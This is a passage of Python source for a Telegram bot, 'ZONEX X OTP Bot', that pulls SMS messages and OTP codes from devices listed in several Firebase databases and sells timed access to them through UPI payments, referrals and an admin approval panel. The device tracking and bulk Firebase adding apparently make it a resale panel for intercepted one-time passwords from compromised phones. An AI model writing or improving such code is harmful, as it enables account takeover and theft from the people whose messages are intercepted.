        [InlineKeyboardButton("🎁 Refer Reward",    callback_data="adm_refer_hours"),
         InlineKeyboardButton("💳 Set UPI",         callback_data="adm_set_upi")],
        [InlineKeyboardButton("📸 Set QR Code",     callback_data="adm_set_qr"),
         InlineKeyboardButton(pend_label,           callback_data="adm_pending")],
        [InlineKeyboardButton("🚫 Ban / Unban",     callback_data="adm_ban_list"),
         InlineKeyboardButton(maint_label,          callback_data="adm_maintenance")],
        [InlineKeyboardButton("🏠 Menu",            callback_data="main_menu")],
    ])

def _fb_online_count(label: str) -> int:
    return sum(1 for d in device_cache.get(label, {}).values() if d.get("online"))

def _fb_total_count(label: str) -> int:
    return len(device_cache.get(label, {}))

def txt_firebase_panel() -> str:
    total_on  = count_online()
    total_dev = count_total()
    total_dbs = len(data["firebase_configs"])
    lines = [
        f"╭━━━ 🔥 <b>FIREBASE MANAGER</b> ━━━╮",
        f"┃ 📊 DBs     : <b>{total_dbs}</b>",
        f"┃ 🟢 Online  : <b>{total_on}</b>",
        f"┃ 📱 Total   : <b>{total_dev}</b>",
        f"┃ 🕐 Sync    : <code>{last_refresh}</code>",
        f"╰━━━━━━━━━━━━━━━━━━━━━━━╯",
    ]
    for i, cfg in enumerate(data["firebase_configs"], 1):
        lb      = cfg["label"]
        on_c    = _fb_online_count(lb)
        tot_c   = _fb_total_count(lb)
        key_txt = "🔑" if cfg.get("key") else "🌐"
        st      = fb_conn_status.get(lb, "")
        st_icon = "🟢" if st == "ok" else ("🔴" if st in ("error", "auth", "timeout") else "⏳")
        sync_t  = fb_last_sync.get(lb, "—")
        lines.append(
            f"{i}. {st_icon} <b>{lb}</b> [{key_txt}]\n"
            f"   ┣ 🟢 <code>{on_c}</code> online\n"
            f"   ┣ 📱 <code>{tot_c}</code> total\n"
            f"   ┗ 🕐 <code>{sync_t}</code>"
        )
    return "\n".join(lines)

def kb_firebase() -> InlineKeyboardMarkup:
    rows = []
    for i, cfg in enumerate(data["firebase_configs"]):
        lb      = cfg["label"]
        on_c    = _fb_online_count(lb)
        tot_c   = _fb_total_count(lb)
        st      = fb_conn_status.get(lb, "")
        st_icon = "🟢" if st == "ok" else ("🔴" if st in ("error","auth","timeout") else "⏳")
        key_icon = "🔑" if cfg.get("key") else "🌐"
        rows.append([
            InlineKeyboardButton(
                f"{st_icon} {lb} {key_icon} · 🟢{on_c}/📱{tot_c}",
                callback_data="noop"
            ),
            InlineKeyboardButton("🗑 Del", callback_data=f"fb_del:{i}"),
        ])
    rows.append([
        InlineKeyboardButton("➕ Add Firebase", callback_data="fb_add"),
        InlineKeyboardButton("📦 Bulk Add",     callback_data="fb_bulk_add"),
    ])
    rows.append([
        InlineKeyboardButton("🔄 Refresh",  callback_data="fb_refresh"),
        InlineKeyboardButton("◀️ Admin",    callback_data="admin"),
    ])
    return InlineKeyboardMarkup(rows)

def kb_plans_admin() -> InlineKeyboardMarkup:
    rows = []
    for i, p in enumerate(data.get("pricing_plans",[])):
        rows.append([
            InlineKeyboardButton(f"📦 {p['label']} · {p['hours']}h · ₹{p['price']}", callback_data="noop"),
            InlineKeyboardButton("🗑", callback_data=f"plan_del:{i}"),
        ])
    rows.append([InlineKeyboardButton("➕ Add Plan", callback_data="plan_add"),
                 InlineKeyboardButton("◀️ Admin",    callback_data="admin")])
    return InlineKeyboardMarkup(rows)

async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    user  = update.effective_user
    uid   = user.id
    name  = user.first_name or "User"
    uname = user.username or name

    ref_uid = None
    for arg in (ctx.args or []):
        if arg.startswith("ref_"):
            try:
                r = int(arg[4:])
                if r != uid: ref_uid = r
            except: pass

    if is_admin(uid):
        ensure_user(uid, uname, name)
        await update.message.reply_chat_action("typing")
        if not device_cache:
            asyncio.create_task(refresh_all())
        await update.message.reply_text(
            txt_welcome_panel(name, uid), reply_markup=kb_main(uid), parse_mode="HTML")
        return ConversationHandler.END

    if is_banned(uid):
        await update.message.reply_text("🚫 <b>Access Denied</b>\n\nAccount banned hai.", parse_mode="HTML")
        return ConversationHandler.END

    if data.get("maintenance", False):
        await update.message.reply_text("🔧 <b>Maintenance Mode</b>\n\nThodi der baad aao.", parse_mode="HTML")
        return ConversationHandler.END

    ensure_user(uid, uname, name, referred_by=ref_uid)
    u = data["users"][str(uid)]

    await update.message.reply_chat_action("typing")
    all_joined, missing = await check_channels(ctx.bot, uid)
    
    if not all_joined:
        await update.message.reply_text(
            f"🤖 <b>ZONEX X OTP Bot</b>\n\nBot use karne ke liye pehle\nyeh channels join karo 👇",
            parse_mode="HTML", reply_markup=kb_channels(missing))
        return ConversationHandler.END

    if not u.get("channels_done"):
        add_hours(uid, WELCOME_HOURS)
        u["channels_done"] = True
        u["key_verified"]  = False
        save_data(data)
        key = get_key(uid)
        if ref_uid and str(ref_uid) in data["users"]:
            rh = get_referral_hours()
            add_hours(ref_uid, rh)
            data["users"][str(ref_uid)]["referral_count"] = data["users"][str(ref_uid)].get("referral_count", 0) + 1
            save_data(data)
            try: await ctx.bot.send_message(ref_uid, f"🎉 <b>Referral Bonus!</b>\n\n+{rh:.0f} Hour add hua!", parse_mode="HTML")
            except: pass
        await update.message.reply_text(
            f"🎉 <b>Welcome!</b>\n\n🎁 {WELCOME_HOURS} Hour FREE access mila!\n\n🗝 Key:\n<code>{key}</code>\n\n👆 Upar se key copy karo aur yahan bhejo",
            parse_mode="HTML")
        return WAIT_KEY

    if not u.get("key_verified"):
        key = get_key(uid)
        await update.message.reply_text(f"🗝 Apni key copy karo aur yahan bhejo:\n\n<code>{key}</code>", parse_mode="HTML")
        return WAIT_KEY

    if not has_access(uid):
        await update.message.reply_text(txt_expired(name), parse_mode="HTML", reply_markup=kb_expired())
        return ConversationHandler.END

    if not device_cache:
        await refresh_all()
    await update.message.reply_text(txt_welcome_panel(name, uid), reply_markup=kb_main(uid), parse_mode="HTML")
    return ConversationHandler.END

async def handle_key_entry(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid  = update.effective_user.id
    name = update.effective_user.first_name or "User"
    text = update.message.text.strip()
    correct_key = get_key(uid)

    if text.upper() != correct_key.upper():
        await update.message.reply_text(f"❌ <b>Galat Key!</b>\n\nSahi key:\n<code>{correct_key}</code>", parse_mode="HTML")
        return WAIT_KEY

    data["users"][str(uid)]["key_verified"] = True
    save_data(data)

    if not device_cache: await refresh_all()
    await update.message.reply_text(f"✅ <b>Key Verified!</b>\n\n" + txt_welcome_panel(name, uid), reply_markup=kb_main(uid), parse_mode="HTML")
    return ConversationHandler.END

async def button(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global last_refresh
    q   = update.callback_query
    cb  = q.data
    uid = q.from_user.id
    nm  = q.from_user.first_name

    if not is_admin(uid) and is_banned(uid):
        await q.answer("🚫 Account banned hai!", show_alert=True); return
    if data.get("maintenance", False) and not is_admin(uid):
        await q.answer("🔧 Maintenance Mode", show_alert=True); return

    if cb.startswith("pay_ok:"):    await q.answer("✅ Processing...", show_alert=False)
    elif cb.startswith("pay_no:"):  await q.answer("❌ Processing...", show_alert=False)
    elif cb == "noop":              await q.answer()
    else:                           await q.answer("⏳ Loading...")

    if cb == "check_join":
        all_joined, missing = await check_channels(ctx.bot, uid)
        if not all_joined:
            await q.answer(f"❌ Abhi bhi join nahi kiya: {', '.join(missing)}", show_alert=True)
            return
        u = data["users"].get(str(uid))
        if not u: ensure_user(uid, q.from_user.username or nm, nm)
        u = data["users"][str(uid)]
        if not u.get("channels_done"):
            add_hours(uid, WELCOME_HOURS)
            u["channels_done"] = True; u["key_verified"] = False
            save_data(data)
            key = get_key(uid)
            await q.edit_message_text(f"🎉 <b>Welcome!</b>\n\n🎁 {WELCOME_HOURS} Hour FREE access mila!\n\n🗝 Key:\n<code>{key}</code>\n\n👆 Upar se key copy karo aur yahan bhejo", parse_mode="HTML")
            ctx.user_data["waiting_key"] = True
        else:
            ctx.user_data["waiting_key"] = True
            key = get_key(uid)
            await q.edit_message_text(f"🗝 Apni key copy karo aur yahan bhejo:\n\n<code>{key}</code>", parse_mode="HTML")
        return

    if (not is_admin(uid) and not has_access(uid) and cb not in ("buy","refer","noop","check_join") and not cb.startswith("buy_plan:")):
        await q.answer("❌ Access expired!", show_alert=True)
        await q.edit_message_text(txt_expired(nm), parse_mode="HTML", reply_markup=kb_expired())
        return

    if cb == "main_menu":
        await q.edit_message_text(txt_welcome_panel(nm, uid), reply_markup=kb_main(uid), parse_mode="HTML")
    
    elif cb.startswith("online:"):
        pg = int(cb.split(":")[1])
        try: await q.edit_message_text("🔄 <b>Syncing Firebase...</b>", parse_mode="HTML")
        except: pass
        async def _safe_clients(cfg):
            try: await refresh_clients_only(cfg)
            except: pass
        await asyncio.gather(*[_safe_clients(cfg) for cfg in data["firebase_configs"]])
        devs = all_online()
        if not devs:
            await q.edit_message_text("🔴 <b>Koi device online nahi</b>", reply_markup=kb_back(), parse_mode="HTML"); return
        await q.edit_message_text(f"📱 <b>Online Devices</b> · <code>{len(devs)}</code>", reply_markup=kb_online(devs, pg), parse_mode="HTML")

    elif cb.startswith("dev:"):
        parts = cb.split(":", 3)
        lb = resolve_label(parts[1])
        did = parts[2]
        page = int(parts[3]) if len(parts) > 3 else 0
        await q.edit_message_text(txt_device_card(lb, did), reply_markup=kb_device(lb, did, page), parse_mode="HTML")

    elif cb.startswith("rfr:"):
        parts = cb.split(":", 3)
        lb = resolve_label(parts[1])
        did = parts[2]
        page = int(parts[3]) if len(parts) > 3 else 0
        cfg = next((c for c in data["firebase_configs"] if c["label"]==lb), None)
        pre_otps = otp_cache.get(lb, {}).get(did, [])
        pre_key = (pre_otps[0]["otp"], pre_otps[0]["sender"], pre_otps[0]["time"]) if pre_otps else None
        fresh_otps = list(pre_otps)
        if cfg:
            try:
                fetched, _ = await fetch_otps(cfg["url"], cfg.get("key",""), did)
                if fetched:
                    otp_cache.setdefault(lb, {})[did] = fetched
                    fresh_otps = fetched
            except: pass
        
        otp_to_show = None
        if fresh_otps:
            top = fresh_otps[0]
            top_key = (top["otp"], top["sender"], top["time"])
            if (top.get("_dt") and top["_dt"] >= now_dt() - timedelta(seconds=30)) or (top_key != pre_key):
                otp_to_show = top
        
        if otp_to_show:
            try: await ctx.bot.send_message(uid, txt_otp_alert(lb, did, otp_to_show, device_cache.get(lb, {}).get(did, {})), parse_mode="HTML")
            except: pass
        await q.edit_message_text(txt_device_card(lb, did), reply_markup=kb_device(lb, did, page), parse_mode="HTML")

    elif cb.startswith("allotp:"):
        parts = cb.split(":", 3)
        lb = resolve_label(parts[1])
        did = parts[2]
        page = int(parts[3]) if len(parts) > 3 else 0
        otps = otp_cache.get(lb, {}).get(did, [])
        if not otps: txt = f"📩 <b>OTPs</b> — <code>{did[:16]}</code>\n\n❌ Koi OTP nahi."
        else:
            lines = [f"📩 <b>All OTPs</b> — <code>{did[:16]}</code>\n{'━'*20}\n"]
            for i, e in enumerate(otps, 1):
                lines.append(f"\n<b>#{i}</b> 🔢 <code>{e['otp']}</code>\n   📤 {e['sender']} ⏰ {e['time']}\n   💬 <i>{e['msg'][:60]}...</i>")
            txt = "".join(lines)
        await q.edit_message_text(txt, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Back", callback_data=f"dev:{parts[1]}:{did}:{page}")]]), parse_mode="HTML")

    elif cb == "stats":
        await q.edit_message_text(txt_stats(), reply_markup=kb_back(), parse_mode="HTML")

    elif cb == "refresh":
        await q.edit_message_text("🔄 <b>Syncing...</b>", parse_mode="HTML")
        await refresh_all()
        await q.edit_message_text(txt_welcome_panel(nm, uid), reply_markup=kb_main(uid), parse_mode="HTML")

    elif cb == "user_panel":
        if is_admin(uid):
            await q.edit_message_text(txt_welcome_panel(nm, uid), reply_markup=kb_main(uid), parse_mode="HTML"); return
        await q.edit_message_text(txt_user_panel(uid), reply_markup=kb_user_panel(), parse_mode="HTML")

    elif cb == "my_key":
        key = get_key(uid); tl = time_left_detailed(uid)
        await q.edit_message_text(f"🔑 <b>Tumhari Key</b>\n\n<code>{key}</code>\n\n⏱ Access: <b>{tl}</b>\n\n<i>Share mat karna.</i>", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Panel", callback_data="user_panel")]]), parse_mode="HTML")

    elif cb == "buy":
        await q.edit_message_text(f"💰 <b>Buy Key — Plans</b>\n\nNiche se plan choose karo 👇", reply_markup=kb_plans_user(), parse_mode="HTML")

    elif cb.startswith("buy_plan:"):
        plan_id = cb.split(":", 1)[1]
        plan = next((p for p in data.get("pricing_plans", []) if p["id"] == plan_id), None)
        if not plan: await q.answer("❌ Plan nahi mila!", show_alert=True); return
        h, price = plan["hours"], plan["price"]
        dur = f"{int(h//720)} Month" if h >= 720 else (f"{int(h//168)} Week" if h >= 168 else (f"{int(h//24)} Din" if h >= 24 else f"{h}h"))
        upi, qr = data.get("upi_id", ""), data.get("qr_file_id", "")
        detail_txt = (f"📦 <b>{dur} Plan</b>\n{'━'*20}\n\n⏱ Duration : {int(h)} Hours\n💵 Price : ₹{price}\n\n"
                      + (f"💳 UPI ID: <code>{upi}</code>\n\n" if upi else "")
                      + f"1️⃣ UPI se ₹{price} bhejo\n2️⃣ Screenshot lo\n3️⃣ <b>Niche screenshot bhejo 👇</b>")
        ctx.user_data["awaiting_payment_screenshot"] = plan_id
        if qr:
            try:
                await q.message.reply_photo(photo=qr, caption=detail_txt, parse_mode="HTML")
                await q.message.delete()
            except: await q.edit_message_text(detail_txt, parse_mode="HTML")
        else: await q.edit_message_text(detail_txt, parse_mode="HTML")

    elif cb == "refer":
        bot_info = await ctx.bot.get_me()
        link = f"https://t.me/{bot_info.username}?start=ref_{uid}"
        refs = data["users"].get(str(uid), {}).get("referral_count", 0)
        rh = get_referral_hours()
        await q.edit_message_text(f"👥 <b>Refer & Earn</b>\n\nHar referral pe <b>+{rh:.0f} Hour</b>!\n\n🔗 Link:\n<code>{link}</code>\n\n✅ Refs: <b>{refs}</b>", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Panel", callback_data="user_panel")]]), parse_mode="HTML")

    elif cb == "admin":
        if not is_admin(uid): await q.answer("⛔", show_alert=True); return
        active = sum(1 for s, u in data["users"].items() if has_access(int(s)))
        await q.edit_message_text(f"👑 <b>Admin Panel</b>\n{'━'*20}\n🟢 Online : {count_online()}\n📱 Total : {count_total()}\n👥 Users : {len(data['users'])}\n🔥 DBs : {len(data['firebase_configs'])}\n🕐 Sync : {last_refresh}", reply_markup=kb_admin(), parse_mode="HTML")

    elif cb == "adm_firebase":
        if not is_admin(uid): await q.answer("⛔", show_alert=True); return
        await q.edit_message_text(txt_firebase_panel(), reply_markup=kb_firebase(), parse_mode="HTML")

    elif cb == "fb_add":
        if not is_admin(uid): await q.answer("⛔", show_alert=True); return
        await q.edit_message_text("🔥 <b>Add Firebase</b>\n\nURL bhejo:\n<code>https://...firebaseio.com</code>", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="adm_firebase")]]))
        ctx.user_data["fb_step"] = "url"

    elif cb == "fb_bulk_add":
        if not is_admin(uid): await q.answer("⛔", show_alert=True); return
        await q.edit_message_text("📦 <b>Bulk Firebase Add</b>\n\nSaare URLs line-by-line paste karo:", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="adm_firebase")]]))
        ctx.user_data["fb_step"] = "bulk"

    elif cb == "fb_refresh":
        if not is_admin(uid): await q.answer("⛔", show_alert=True); return
        await q.edit_message_text("🔄 <b>Refreshing...</b>", parse_mode="HTML")
        async def _safe(cfg):
            try: await refresh_firebase(cfg)
            except: pass
        await asyncio.gather(*[_safe(cfg) for cfg in data["firebase_configs"]])
        last_refresh = now_dt().strftime("%H:%M:%S")
        await q.edit_message_text(txt_firebase_panel(), reply_markup=kb_firebase(), parse_mode="HTML")

    elif cb.startswith("fb_del:"):
        if not is_admin(uid): await q.answer("⛔", show_alert=True); return
        idx = int(cb.split(":")[1])
        if len(data["firebase_configs"]) <= 1: await q.answer("❌ Kam se kam 1 DB chahiye!", show_alert=True); return
        await q.edit_message_text(f"⚠️ <b>Delete Confirm?</b>\n\nIsko delete karne se data hat jayega.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("✅ Haan", callback_data=f"fb_del_ok:{idx}")],[InlineKeyboardButton("❌ Cancel", callback_data="adm_firebase")]]), parse_mode="HTML")

    elif cb.startswith("fb_del_ok:"):
        if not is_admin(uid): await q.answer("⛔", show_alert=True); return
        idx = int(cb.split(":")[1])
        if 0 <= idx < len(data["firebase_configs"]) and len(data["firebase_configs"]) > 1:
            removed = data["firebase_configs"].pop(idx)
            save_data(data)
            device_cache.pop(removed["label"], None); otp_cache.pop(removed["label"], None)
            await q.edit_message_text("✅ <b>Deleted!</b>", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Back", callback_data="adm_firebase")]]), parse_mode="HTML")

    elif cb == "adm_plans":
        if not is_admin(uid): await q.answer("⛔", show_alert=True); return
        await q.edit_message_text("💰 <b>Pricing Plans</b>", reply_markup=kb_plans_admin(), parse_mode="HTML")

    elif cb == "plan_add":
        if not is_admin(uid): await q.answer("⛔", show_alert=True); return
        await q.edit_message_text("💰 <b>New Plan</b>\n\nKitne hours ka plan hai? (e.g. 24)", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="adm_plans")]]), parse_mode="HTML")
        ctx.user_data["plan_step"] = "hours"

    elif cb.startswith("pay_ok:"):
        if not is_admin(uid): await q.answer("⛔ Access Denied!", show_alert=True); return
        pay_id = cb.split(":", 1)[1]
        pay = data.get("pending_payments", {}).get(pay_id)
        if not pay: await q.answer("❌ Request nahi mila!", show_alert=True); return
        if pay.get("status") != "pending": await q.answer(f"⚠️ Already {pay.get('status')}!", show_alert=True); return
        
        try:
            target_uid, hours = pay["user_id"], pay["plan_hours"]
            add_hours(target_uid, hours)
            pay["status"] = "approved"
            save_data(data)
            new_tl = time_left_detailed(target_uid)
            try:
                if q.message.caption is not None:
                    await q.edit_message_caption(caption=(q.message.caption or "") + f"\n\n✅ <b>APPROVED</b> — {int(hours)}h add hua\n⏱ {new_tl}", parse_mode="HTML")
                else:
                    await q.edit_message_text(text=(q.message.text or "") + f"\n\n✅ <b>APPROVED</b> — {int(hours)}h add hua\n⏱ {new_tl}", parse_mode="HTML")
            except: pass
            await q.answer("✅ Approved! User ko access mil gaya.", show_alert=True)
            try:
                await ctx.bot.send_message(target_uid, f"🎉 <b>Payment Approved!</b>\n\n📦 {pay['plan_label']}\n⏱ +{int(hours)}h Add hua\n\nAccess: {new_tl}", parse_mode="HTML")
            except: pass
        except Exception as e:
            logger.exception(e)
            await q.answer("❌ Error! Logs check karo.", show_alert=True)

    elif cb.startswith("pay_no:"):
        if not is_admin(uid): await q.answer("⛔", show_alert=True); return
        pay_id = cb.split(":", 1)[1]
        pay = data.get("pending_payments", {}).get(pay_id)
        if not pay: await q.answer("❌ Request nahi mila!", show_alert=True); return
        if pay.get("status") != "pending": await q.answer(f"Already {pay.get('status')}!", show_alert=True); return
        pay["status"] = "rejected"
        save_data(data)
        try:
            if q.message.caption is not None: await q.edit_message_caption(caption=(q.message.caption or "") + "\n\n❌ <b>REJECTED</b>", parse_mode="HTML")
            else: await q.edit_message_text(text=(q.message.text or "") + "\n\n❌ <b>REJECTED</b>", parse_mode="HTML")
        except: pass
        await q.answer("❌ Rejected.", show_alert=True)

    elif cb == "noop":
        pass

async def text_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid, nm, text, ud = update.effective_user.id, update.effective_user.first_name or "User", update.message.text.strip(), ctx.user_data
    if text.startswith("/"): return

    if ud.get("waiting_key"):
        if text.upper() != get_key(uid).upper():
            await update.message.reply_text(f"❌ Galat Key!\n<code>{get_key(uid)}</code>", parse_mode="HTML"); return
        ud.pop("waiting_key")
        data["users"][str(uid)]["key_verified"] = True; save_data(data)
        if not device_cache: await refresh_all()
        await update.message.reply_text(f"✅ <b>Verified!</b>\n\n" + txt_welcome_panel(nm, uid), reply_markup=kb_main(uid), parse_mode="HTML")
        return

    if ud.get("fb_step") == "url":
        ud.pop("fb_step"); raw = text.strip().rstrip("/")
        if not raw.startswith("http"): raw = "https://" + raw
        ud["fb_url"] = raw; ud["fb_step"] = "api_key"
        await update.message.reply_text("✅ URL Set!\n\nAPI Key bhejo (ya /skip likho public ke liye):", parse_mode="HTML"); return

    if ud.get("fb_step") == "api_key":
        api_key = "" if text.strip() == "/skip" else text.strip()
        ud["fb_api_key"] = api_key; ud["fb_step"] = "label"
        await update.message.reply_text("✅ Key Set!\n\nAb iska naam/label do:", parse_mode="HTML"); return

    if ud.get("fb_step") == "label":
        new_url = ud.pop("fb_url", ""); api_key = ud.pop("fb_api_key", "")
        ud.pop("fb_step"); label = text.strip()[:30] or "Firebase DB"
        new_cfg = {"url": new_url, "label": label, "key": api_key}
        data["firebase_configs"].append(new_cfg); save_data(data)
        # Turant scan
        asyncio.create_task(refresh_firebase(new_cfg)) 
        await update.message.reply_text(f"✅ <b>Added!</b>\n\nFirebase {label} turant scan ho raha hai...", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ List", callback_data="adm_firebase")]]), parse_mode="HTML")
        return

    if ud.get("plan_step") == "hours":
        try: hours = float(text)
        except: await update.message.reply_text("❌ Number bhejo"); return
        ud["plan_hours"] = hours; ud["plan_step"] = "price"
        await update.message.reply_text("✅ Time Set!\n\nPrice kitna hai? (₹)", parse_mode="HTML"); return

    if ud.get("plan_step") == "price":
        try: price = int(text)
        except: await update.message.reply_text("❌ Number bhejo"); return
        hours = ud.pop("plan_hours"); ud.pop("plan_step")
        data["pricing_plans"].append({"id":f"p{random.randint(1000,9999)}","hours":hours,"price":price,"label":f"{int(hours)}h"})
        save_data(data); await update.message.reply_text("✅ Plan Add Ho Gaya!", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Plans", callback_data="adm_plans")]]), parse_mode="HTML"); return

async def photo_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid, nm, ud, photo = update.effective_user.id, update.effective_user.first_name or "User", ctx.user_data, update.message.photo[-1]

    if is_admin(uid) and ud.get("awaiting_qr"):
        ud.pop("awaiting_qr"); data["qr_file_id"] = photo.file_id; save_data(data)
        await update.message.reply_text("✅ QR Set!", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Admin", callback_data="admin")]]), parse_mode="HTML"); return

    plan_id = ud.pop("awaiting_payment_screenshot", None)
    if plan_id:
        plan = next((p for p in data.get("pricing_plans", []) if p["id"] == plan_id), None)
        if plan:
            pay_id = "".join(random.choices(string.ascii_uppercase + string.digits, k=6))
            data.setdefault("pending_payments", {})[pay_id] = {"user_id": uid, "user_name": nm, "plan_id": plan_id, "plan_label": plan["label"], "plan_hours": plan["hours"], "plan_price": plan["price"], "screenshot_file_id": photo.file_id, "timestamp": now_str(), "status": "pending"}
            save_data(data)
            await update.message.reply_text("✅ <b>Screenshot Mila!</b>\n\nAdmin approve karega toh access mil jaayega.", parse_mode="HTML")
            admin_caption = f"💰 <b>New Payment!</b>\n\n👤 Name: {nm}\n🆔 ID: {uid}\n📦 Plan: {plan['label']}\n💵 Amount: ₹{plan['price']}\n\nID: <code>{pay_id}</code>"
            admin_kb = InlineKeyboardMarkup([[InlineKeyboardButton("✅ Approve", callback_data=f"pay_ok:{pay_id}"), InlineKeyboardButton("❌ Reject", callback_data=f"pay_no:{pay_id}")]])
            for admin_id in ADMIN_IDS:
                try: await ctx.bot.send_photo(admin_id, photo=photo.file_id, caption=admin_caption, parse_mode="HTML", reply_markup=admin_kb)
                except: pass
        return

async def auto_fetch(ctx: ContextTypes.DEFAULT_TYPE):
    await refresh_all()

async def _on_startup(app):
    await _sync_from_firebase_on_startup()

def main():
    if not BOT_TOKEN: return
    app = Application.builder().token(BOT_TOKEN).post_init(_on_startup).concurrent_updates(True).build()
    conv = ConversationHandler(entry_points=[CommandHandler("start", cmd_start)], states={WAIT_KEY: [MessageHandler(filters.TEXT & ~filters.COMMAND, handle_key_entry)]}, fallbacks=[CommandHandler("start", cmd_start)], per_message=False)
    app.add_handler(conv)
    app.add_handler(CallbackQueryHandler(button))
    app.add_handler(MessageHandler(filters.PHOTO, photo_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_handler))
    app.job_queue.run_repeating(auto_fetch, interval=AUTO_REFRESH, first=3, name="auto_fetch")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)

if __name__ == "__main__":
    main()
